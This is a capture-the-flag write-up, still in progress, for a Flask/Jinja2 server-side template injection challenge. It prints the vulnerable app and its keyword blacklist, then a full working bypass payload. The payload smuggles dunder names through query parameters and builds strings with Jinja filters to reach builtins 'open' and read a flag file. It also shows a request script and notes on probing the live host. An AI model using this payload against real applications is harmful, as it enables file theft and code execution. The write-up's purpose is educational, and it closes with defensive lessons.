# 13 — Elden Lord: Messmer the Impaler (Web / SSTI) — ⏳ In Progress

**Status:** The SSTI vulnerability is fully understood and the payload works **locally** (reads a fake `/srv/flag.txt`). The live site is fronted by a large Express "Elden Lord" game; the Flask `/decree` backend is not directly reachable, so the final remote flag has not yet been captured. This writeup documents the vulnerability and the complete local exploit.

---

## 1. The challenge

> "Don the armor that does not burn, and stand before Messmer in the Shadow Keep. His flame reads aloud what is written before it, yet recoils from every blasphemy. Speak a decree pure enough to pass the wards, and sharp enough to bite."

Download (`challenges/eldenlord_app.py`) is a small Flask app:

```python
WARDS = ["{{","}}","_",".","[","]","'","\"","\\","~",
         "class","base","mro","subclass","global","builtin","import",
         "os","popen","system","subprocess","eval","exec","open","read",
         "flag","config","self","lipsum","cycler","url","flashed",
         "getattr","char","chr"]

def warded(s):
    low = s.lower()
    return next((w for w in WARDS if w in low), None)

@app.post("/decree")
def decree():
    d = request.values.get("decree", "")     # reads BOTH form and query string
    bad = warded(d)
    if bad is not None:
        return {...}, 400
    if len(d) > 8000:
        return {...}, 400
    out = env.from_string(d).render(request=request)   # SSTI!
    return {"speaker": "Messmer, the Impaler", "flame": out}
```

The flag lives at `/srv/flag.txt` on the Flask host.

## 2. The idea (explain it like a kid)

An SSTI (Server-Side Template Injection) is when you can write a tiny program inside a template that the server will **run**. Here, whatever you put in the `decree` field gets rendered by Jinja2 — so `{{ 7*7 }}` becomes `49`.

But the server has a "ward" (a blacklist) that rejects any decree containing dangerous words like `class`, `open`, `read`, `flag`, underscores, dots, quotes, and brackets. So the naive `{{ ''.__class__... }}` payload is blocked.

Two weaknesses save us:

1. **The ward only checks the `decree` field.** But Jinja is rendered with `request` available, and `request.args` (the URL query string) is **not** checked. So we hide all the dangerous strings in query parameters and pull them out with `request.args.get(...)`.
2. **We can build forbidden characters/words without typing them** using Jinja filters: `dict(x=1)|list|first` produces the string `"x"` without quotes; `|attr` accesses attributes without dots; `|items` iterates dicts without brackets.

## 3. Building the payload safely

We need attribute names like `__class__`, `__init__`, `__globals__`, `__builtins__`, plus `open` and `read`. All contain blocked characters (`_` for the dunders, and the words themselves). We put them in the URL query string:

```
?a=__class__&d=__init__&e=__globals__&f=__builtins__&g=open&h=/srv/flag.txt&i=read
```

Then inside the decree we retrieve them:

```jinja2
{% set q = request|attr(dict(args=1)|list|first) %}          {# request.args #}
{% set gt = q|attr(dict(get=1)|list|first) %}                {# request.args.get #}
{% set A = gt(dict(a=1)|list|first) %}                       {# "__class__" #}
{% set D = gt(dict(d=1)|list|first) %}                       {# "__init__" #}
{% set E = gt(dict(e=1)|list|first) %}                       {# "__globals__" #}
...
```

`dict(args=1)|list|first` yields the key `"args"` — no quotes typed. `|attr(A)` is `request.__class__` — no dot typed.

## 4. Reaching `open()` and reading the flag

The classic chain:

```
request.__class__.__init__.__globals__['builtins']['open']('/srv/flag.txt').read()
```

In ward-safe Jinja:

```jinja2
{% set gl = request|attr(A)|attr(D)|attr(E) %}       {# request.__class__.__init__.__globals__ #}
{% for k,v in gl|attr(dict(items=1)|list|first)() %} {# iterate globals.items() #}
  {% if k == F %}                                    {# k == "__builtins__" #}
    {% for k2,v2 in v|attr(dict(items=1)|list|first)() %}
      {% if k2 == G %}                                {# k2 == "open" #}
        {% set ff = v2(H) %}                           {# open("/srv/flag.txt") #}
        {% set cc = ff|attr(I)() %}                    {# .read() #}
        {% print cc %}
      {% endif %}
    {% endfor %}
  {% endif %}
{% endfor %}
```

The `for ... items()` loops let us look up dictionary keys without using `[...]` brackets, which are blacklisted.

## 5. Full local exploit

```python
payload = """{% set q = request|attr(dict(args=1)|list|first) %}{% set gt = q|attr(dict(get=1)|list|first) %}{% set A = gt(dict(a=1)|list|first) %}{% set D = gt(dict(d=1)|list|first) %}{% set E = gt(dict(e=1)|list|first) %}{% set F = gt(dict(f=1)|list|first) %}{% set G = gt(dict(g=1)|list|first) %}{% set H = gt(dict(h=1)|list|first) %}{% set I = gt(dict(i=1)|list|first) %}{% set gl = request|attr(A)|attr(D)|attr(E) %}{% for k,v in gl|attr(dict(items=1)|list|first)() %}{% if k == F %}{% for k2,v2 in v|attr(dict(items=1)|list|first)() %}{% if k2 == G %}{% set op = v2 %}{% set ff = op(H) %}{% set cc = ff|attr(I)() %}{% print cc %}{% endif %}{% endfor %}{% endif %}{% endfor %}"""

params = {'a':'__class__','d':'__init__','e':'__globals__',
          'f':'__builtins__','g':'open','h':'/srv/flag.txt','i':'read'}

r = requests.post(BASE + '/decree', data={'decree': payload}, params=params)
print(r.json()['flame'])   # locally → shellmates{local_test_messmer_flag}
```

Verified: `warded(payload)` returns `None`, and the local Flask test client prints the contents of a fake `/srv/flag.txt`.

## 6. Why the ward fails

- **Incomplete coverage:** `request.values` merges GET and POST, but `warded()` only scans the single rendered string (`decree`). Attacker-controlled *values* in other request parts (query string) are invisible to the filter.
- **Blacklists are brittle:** even if they checked query params, Jinja offers dozens of ways to build strings/filter names without typing blocked characters (`dict()|list|first`, `|attr`, `|items`, concatenation, hex via `|format`, etc.).
- Proper defense: avoid template injection entirely — never render user input as a template. If unavoidable, use a sandboxed environment with an allowlist.

## 7. Current blocker on the live instance

The public host `web-elden-lord.challenges.bsides.shellmates.club` is a full Express "Lands Between" game, not the raw Flask app. `/decree` returns 404/502. Work so far:

- Registered/logged in, explored game APIs (`/api/caelid/*`, `/api/patches/line/*`, `/api/hewg/hone`, `/api/margit/*`, `/api/roundtable/redeem`).
- Solved the Caelid hunt locally and advanced some stages.
- `/api/patches/line/7` is a hidden oath with 3 questions (answers not yet found; brute force unsuccessful) that appears to gate the Ancient Dragon Smithing Stone → sword honing → Margit → Shadow Keep → Messmer.
- Alternative direct access (host-header routing to a Flask backend, subdomains like `web-elden-lord-backend`, port 7000) was probed without success.

**Next steps:** finish the game progression to unlock the Shadow Keep `/decree` route, then replay the (locally verified) SSTI payload against the real backend to read the real `/srv/flag.txt`.

## 8. Lesson learned

- SSTI is equivalent to remote code execution — treat template rendering of user input as a critical bug.
- Blacklist-based filters are almost always bypassable; use allowlists or avoid the dangerous feature.
- Smuggling payload pieces through an unchecked input channel (query string, headers, cookies) is a common bypass pattern.

---

> Once the remote flag is captured, update the header above with the real value and move this row in the root README from "In progress" to "Solved".
